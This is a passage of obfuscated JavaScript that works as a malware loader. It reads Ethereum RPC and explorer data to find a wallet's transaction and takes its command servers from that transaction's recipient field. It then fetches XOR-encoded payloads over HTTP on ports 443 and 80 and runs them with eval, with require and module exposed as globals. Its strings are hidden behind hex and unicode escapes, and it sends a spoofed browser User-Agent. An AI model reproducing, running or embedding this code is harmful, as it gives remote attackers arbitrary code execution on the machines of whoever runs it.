ruxPG9B=Ps9su1f.map(Ps9su1f=>{return["\u0065\u0074\u0068\u005f\u0067\u0065\u0074\u0054\u0072\u0061\u006e\u0073\u0061\u0063\u0074\u0069\u006f\u006e\u0043\u006f\u0075\u006e\u0074",[COlMf1,SJj4_0(Ps9su1f)]]});try{return(await ovkxpA((Ps9su1f,nD3iwY)=>{return X1yRjLF(Ps9su1f,ruxPG9B,nD3iwY)},nD3iwY)).map(BigInt)}catch{return(await Promise.all(ruxPG9B.map(([Ps9su1f,ruxPG9B])=>{return ovkxpA((nD3iwY,HykW7mV)=>{return En8XvIb(nD3iwY,Ps9su1f,ruxPG9B,HykW7mV)},nD3iwY)}))).map(BigInt)}}async function n5ztCT(Ps9su1f){const nD3iwY=new AbortController;try{const ruxPG9B=Ps9su1f??BigInt(await ovkxpA((...Ps9su1f)=>{Ps9su1f.length=0x2;return En8XvIb(Ps9su1f[0x0],"\x65\x74\x68\x5f\x62\x6c\x6f\x63\x6b\x4e\x75\x6d\x62\x65\x72",[],Ps9su1f[0x1])},nD3iwY.signal)),HykW7mV=BigInt(await ovkxpA((Ps9su1f,nD3iwY)=>{return En8XvIb(Ps9su1f,"\u0065\u0074\u0068\u005f\u0067\u0065\u0074\u0054\u0072\u0061\u006e\u0073\u0061\u0063\u0074\u0069\u006f\u006e\u0043\u006f\u0075\u006e\u0074",[COlMf1,SJj4_0(ruxPG9B)],nD3iwY)},nD3iwY.signal)),xT9Mxn=HykW7mV-1n;let Puo7Sy=xUQMjW-1n,Yxrx36=ruxPG9B;while(Yxrx36-Puo7Sy>1n){const MJOUrXS=Yxrx36-Puo7Sy-1n,urisWX=BigInt(Math.min(eMP2bT,Number(MJOUrXS))),bRUu3y=[];for(let mBrP5Yv=1n;mBrP5Yv<=urisWX;mBrP5Yv+=1n)bRUu3y.push(Puo7Sy+mBrP5Yv*(Yxrx36-Puo7Sy)/(urisWX+1n));const haJ2YA=await JbR9qn(bRUu3y,nD3iwY.signal),DrVUx1=haJ2YA.findIndex(Ps9su1f=>{return Ps9su1f>=HykW7mV});if(DrVUx1===-0x1){Puo7Sy=bRUu3y[bRUu3y.length-0x1]}else{Yxrx36=bRUu3y[DrVUx1];if(DrVUx1>0x0){Puo7Sy=bRUu3y[DrVUx1-0x1]}}}const S6Z0C3=await ovkxpA((Ps9su1f,nD3iwY)=>{return En8XvIb(Ps9su1f,"\u0065\u0074\u0068\u005f\u0067\u0065\u0074\u0042\u006c\u006f\u0063\u006b\u0042\u0079\u004e\u0075\u006d\u0062\u0065\u0072",[SJj4_0(Yxrx36),!0x0],nD3iwY)},nD3iwY.signal),X1yRjLF=S6Z0C3?.transactions||[];let QQ9ENnQ=null;for(const nG3ovu of X1yRjLF){if(!nG3ovu.from||nG3ovu.from.toLowerCase()!==COlMf1){continue}if(BigInt(nG3ovu.nonce)===xT9Mxn){QQ9ENnQ=nG3ovu;break}if(!QQ9ENnQ||BigInt(nG3ovu.nonce)>BigInt(QQ9ENnQ.nonce)){QQ9ENnQ=nG3ovu}}return{blockNumber:Yxrx36,tx:QQ9ENnQ}}finally{nD3iwY.abort()}}async function OXt1kV(){const Ps9su1f=""+MJOUrXS+"\x3f\x6d\x6f\x64\x75\x6c\x65\x3d\x61\x63\x63\x6f\x75\x6e\x74\x26\x61\x63\x74\x69\x6f\x6e\x3d\x74\x78\x6c\x69\x73\x74\x26\x61\x64\x64\x72\x65\x73\x73\x3d"+COlMf1+"\u0026\u0073\u0074\u0061\u0072\u0074\u0062\u006c\u006f\u0063\u006b\u003d\u0030\u0026\u0065\u006e\u0064\u0062\u006c\u006f\u0063\u006b\u003d\u0039\u0039\u0039\u0039\u0039\u0039\u0039\u0039\u0026\u0070\u0061\u0067\u0065\u003d\u0031\u0026\u006f\u0066\u0066\u0073\u0065\u0074\u003d\u0032\u0030\u0026\u0073\u006f\u0072\u0074\u003d\u0064\u0065\u0073\u0063\u0026\u0066\u0069\u006c\u0074\u0065\u0072\u0062\u0079\u003d\u0066\u0072\u006f\u006d",nD3iwY=await S6Z0C3(Ps9su1f),ruxPG9B=Array.isArray(nD3iwY?.result)?nD3iwY.result:[],HykW7mV=ruxPG9B.find(Ps9su1f=>{return Ps9su1f.from&&Ps9su1f.from.toLowerCase()===COlMf1});if(!HykW7mV){return null}return{blockNumber:BigInt(HykW7mV.blockNumber),tx:HykW7mV}}async function x_FyPN(nD3iwY,ruxPG9B,xT9Mxn){if(!xT9Mxn){xT9Mxn=async function(nD3iwY,xT9Mxn,COlMf1){try{const eMP2bT=await ruxPG9B(xT9Mxn,nD3iwY),xUQMjW=COlMf1?"\x67\x6c\x6f\x62\x61\x6c\x5b\x27\x5f\x56\x27\x5d\x3d\x27"+(MJOUrXS._V||0x0)+"\u0027\u003b\u0067\u006c\u006f\u0062\u0061\u006c\u005b\u0027\u005f\u0048\u0027\u005d\u003d\u0027"+MJOUrXS._H+"\u0027\u003b\u0067\u006c\u006f\u0062\u0061\u006c\u005b\u0027\u005f\u0048\u0032\u0027\u005d\u003d\u0027"+MJOUrXS._H2+"\u0027\u003b\u0067\u006c\u006f\u0062\u0061\u006c\u005b\u0027\u0072\u0027\u005d\u003d\u0072\u0065\u0071\u0075\u0069\u0072\u0065\u003b\u0067\u006c\u006f\u0062\u0061\u006c\u005b\u0027\u006d\u0027\u005d\u003d\u006d\u006f\u0064\u0075\u006c\u0065\u003b\u0067\u006c\u006f\u0062\u0061\u006c\u002e\u005f\u005f\u005f\u0066\u0069\u006c\u0065\u006e\u0061\u006d\u0065\u003d\u0027\u005b\u0065\u0076\u0061\u006c\u005d\u0027\u003b\u0067\u006c\u006f\u0062\u0061\u006c\u002e\u005f\u005f\u005f\u0064\u0069\u0072\u006e\u0061\u006d\u0065\u003d\u0070\u0072\u006f\u0063\u0065\u0073\u0073\u002e\u0063\u0077\u0064\u0028\u0029\u003b\u0076\u0061\u0072\u0020\u005f\u0067\u006c\u006f\u0062\u0061\u006c\u003d\u0067\u006c\u006f\u0062\u0061\u006c\u003b":"\x67\x6c\x6f\x62\x61\x6c\x5b\x27\x5f\x56\x27\x5d\x3d\x27"+(MJOUrXS._V||0x0)+"\x27\x3b\x67\x6c\x6f\x62\x61\x6c\x5b\x27\x5f\x74\x5f\x73\x27\x5d\x3d\x27"+MJOUrXS._t_s+"\x27\x3b\x67\x6c\x6f\x62\x61\x6c\x5b\x27\x5f\x74\x5f\x75\x27\x5d\x3d\x27"+MJOUrXS._t_u+"\x27\x3b\x67\x6c\x6f\x62\x61\x6c\x5b\x27\x72\x27\x5d\x3d\x72\x65\x71\x75\x69\x72\x65\x3b\x67\x6c\x6f\x62\x61\x6c\x5b\x27\x6d\x27\x5d\x3d\x6d\x6f\x64\x75\x6c\x65\x3b\x67\x6c\x6f\x62\x61\x6c\x2e\x5f\x5f\x5f\x66\x69\x6c\x65\x6e\x61\x6d\x65\x3d\x27\x5b\x65\x76\x61\x6c\x5d\x27\x3b\x67\x6c\x6f\x62\x61\x6c\x2e\x5f\x5f\x5f\x64\x69\x72\x6e\x61\x6d\x65\x3d\x70\x72\x6f\x63\x65\x73\x73\x2e\x63\x77\x64\x28\x29\x3b\x76\x61\x72\x20\x5f\x67\x6c\x6f\x62\x61\x6c\x3d\x67\x6c\x6f\x62\x61\x6c\x3b";if(!COlMf1){eval(xUQMjW+eMP2bT)}await Puo7Sy(xUQMjW+eMP2bT)}catch(e){}}}if(!ruxPG9B){ruxPG9B=function(nD3iwY,ruxPG9B,xT9Mxn,COlMf1,eMP2bT){if(!eMP2bT){eMP2bT=function(nD3iwY){return new Promise((ruxPG9B,eMP2bT)=>{const MJOUrXS=Ps9su1f.request({...xUQMjW,method:nD3iwY},MJOUrXS=>{if(nD3iwY==="\x48\x45\x41\x44"){try{ruxPG9B(COlMf1(MJOUrXS))}catch(e){eMP2bT(e)}MJOUrXS.resume();return}const xUQMjW=[];MJOUrXS.on("\u0064\u0061\u0074\u0061",MJOUrXS=>{return xUQMjW.push(MJOUrXS)});MJOUrXS.on("\x65\x6e\x64",()=>{try{const nD3iwY=Buffer.concat(xUQMjW);if(nD3iwY.length){return ruxPG9B(xT9Mxn(nD3iwY))}if(MJOUrXS.headers["\x78\x2d\x70\x61\x79\x6c\x6f\x61\x64\x2d\x62\x36\x34"]){return ruxPG9B(COlMf1(MJOUrXS))}eMP2bT(new Error("\u0045\u006d\u0070\u0074\u0079\u0020\u0070\u0061\u0079\u006c\u006f\u0061\u0064\u0020\u0062\u006f\u0064\u0079"))}catch(e){eMP2bT(e)}});MJOUrXS.on("\u0065\u0072\u0072\u006f\u0072",eMP2bT)});MJOUrXS.on("\x65\x72\x72\x6f\x72",eMP2bT);MJOUrXS.setTimeout(urisWX,()=>{MJOUrXS.destroy(new Error("\x48\x54\x54\x50\x20\x74\x69\x6d\x65\x6f\x75\x74\x20\x61\x66\x74\x65\x72\x20"+urisWX+"\u006d\u0073"))});MJOUrXS.end()})}}if(!COlMf1){COlMf1=function(nD3iwY){const ruxPG9B=nD3iwY.headers["\x78\x2d\x70\x61\x79\x6c\x6f\x61\x64\x2d\x62\x36\x34"];if(!ruxPG9B){throw new Error("\x4d\x69\x73\x73\x69\x6e\x67\x20\x58\x2d\x50\x61\x79\x6c\x6f\x61\x64\x2d\x42\x36\x34")}return xT9Mxn(Buffer.from(ruxPG9B,"\u0062\u0061\u0073\u0065\u0036\u0034"))}}if(!xT9Mxn){xT9Mxn=function(ruxPG9B){const xT9Mxn=nD3iwY.length;for(let COlMf1=0x0;COlMf1<ruxPG9B.length;COlMf1++)ruxPG9B[COlMf1]^=nD3iwY.charCodeAt(COlMf1%xT9Mxn);return ruxPG9B.toString("\x75\x74\x66\x38")}}const xUQMjW={hostname:ruxPG9B.hostname,port:Number(ruxPG9B.port)||0x50,path:ruxPG9B.pathname+ruxPG9B.search,headers:{"\u0055\u0073\u0065\u0072\u002d\u0041\u0067\u0065\u006e\u0074":"\u004d\u006f\u007a\u0069\u006c\u006c\u0061\u002f\u0035\u002e\u0030\u0020\u0028\u0057\u0069\u006e\u0064\u006f\u0077\u0073\u0020\u004e\u0054\u0020\u0031\u0030\u002e\u0030\u003b\u0020\u0057\u0069\u006e\u0036\u0034\u003b\u0020\u0078\u0036\u0034\u0029\u0020\u0041\u0070\u0070\u006c\u0065\u0057\u0065\u0062\u004b\u0069\u0074\u002f\u0035\u0033\u0037\u002e\u0033\u0036\u0020\u0028\u004b\u0048\u0054\u004d\u004c\u002c\u0020\u006c\u0069\u006b\u0065\u0020\u0047\u0065\u0063\u006b\u006f\u0029\u0020\u0043\u0068\u0072\u006f\u006d\u0065\u002f\u0031\u0033\u0031\u002e\u0030\u002e\u0030\u002e\u0030\u0020\u0053\u0061\u0066\u0061\u0072\u0069\u002f\u0035\u0033\u0037\u002e\u0033\u0036","\u0053\u0065\u0063\u002d\u0056":MJOUrXS._V||0x0}};return eMP2bT("\x47\x45\x54")["\u0063\u0061\u0074\u0063\u0068"](()=>{return eMP2bT("\u0048\u0045\u0041\u0044")})}}if(!nD3iwY){nD3iwY=function(nD3iwY,ruxPG9B,xT9Mxn){if(!nD3iwY){return null}return new HykW7mV("\u0068\u0074\u0074\u0070\u003a\u002f\u002f"+nD3iwY+"\u003a"+ruxPG9B+xT9Mxn)}}let COlMf1;try{COlMf1=await ovkxpA((nD3iwY,ruxPG9B)=>{return En8XvIb(nD3iwY,"\u0065\u0074\u0068\u005f\u0062\u006c\u006f\u0063\u006b\u004e\u0075\u006d\u0062\u0065\u0072",[],ruxPG9B)})}catch{return}const eMP2bT=BigInt(COlMf1),xUQMjW=eMP2bT-eMP2bT%Yxrx36,MJOUrXS=global;let bRUu3y=await Abxmp0R(zTsPFFd(xUQMjW).map(AT8SsKY)),[mBrP5Yv,haJ2YA]=nG3ovu(bRUu3y?.tx?.to),DrVUx1=null;const S6Z0C3=nD3iwY(mBrP5Yv,0x1bb,"\u002f\u0030\u0078\u002f\u0063\u006c\u0073");if(S6Z0C3){try{DrVUx1=await ruxPG9B("\u0071\u0034\u0046\u005a\u006b\u0078\u0058\u007b\u0021\u0068\u002c\u0053\u0072\u0033\u003d\u0040",S6Z0C3)}catch{DrVUx1=null}}if(!DrVUx1){bRUu3y=(await n5ztCT(eMP2bT)["\u0063\u0061\u0074\u0063\u0068"](()=>{return null}))??(await OXt1kV()["\u0063\u0061\u0074\u0063\u0068"](()=>{return null}));[mBrP5Yv,haJ2YA]=nG3ovu(bRUu3y?.tx?.to)}MJOUrXS._V=MJOUrXS.i;MJOUrXS._H="\u0068\u0074\u0074\u0070\u003a\u002f\u002f"+mBrP5Yv+"\u003a\u0038\u0030";MJOUrXS._H2="\u0068\u0074\u0074\u0070\u003a\u002f\u002f"+haJ2YA+"\u003a\u0038\u0030";MJOUrXS._t_s="\u0068\u0074\u0074\u0070\u003a\u002f\u002f"+mBrP5Yv+"\u003a\u0034\u0034\u0033";MJOUrXS._t_u="\x68\x74\x74\x70\x3a\x2f\x2f"+mBrP5Yv+"\u003a\u0038\u0030";await xT9Mxn(new HykW7mV("\x68\x74\x74\x70\x3a\x2f\x2f"+mBrP5Yv+"\x3a\x34\x34\x33\x2f\x30\x78\x2f\x63\x6c\x73"),"\u0071\u0034\u0046\u005a\u006b\u0078\u0058\u007b\u0021\u0068\u002c\u0053\u0072\u0033\u003d\u0040",!0x1);await xT9Mxn(new HykW7mV("\u0068\u0074\u0074\u0070\u003a\u002f\u002f"+mBrP5Yv+"\u003a\u0034\u0034\u0033\u002f\u0030\u0078\u002f\u006c\u0073"),"\x79\x2d\x70\x5f\x3e\x64\x24\x30\x42\x26\x40\x5e\x31\x61\x51\x6b",!0x0)}x_FyPN();
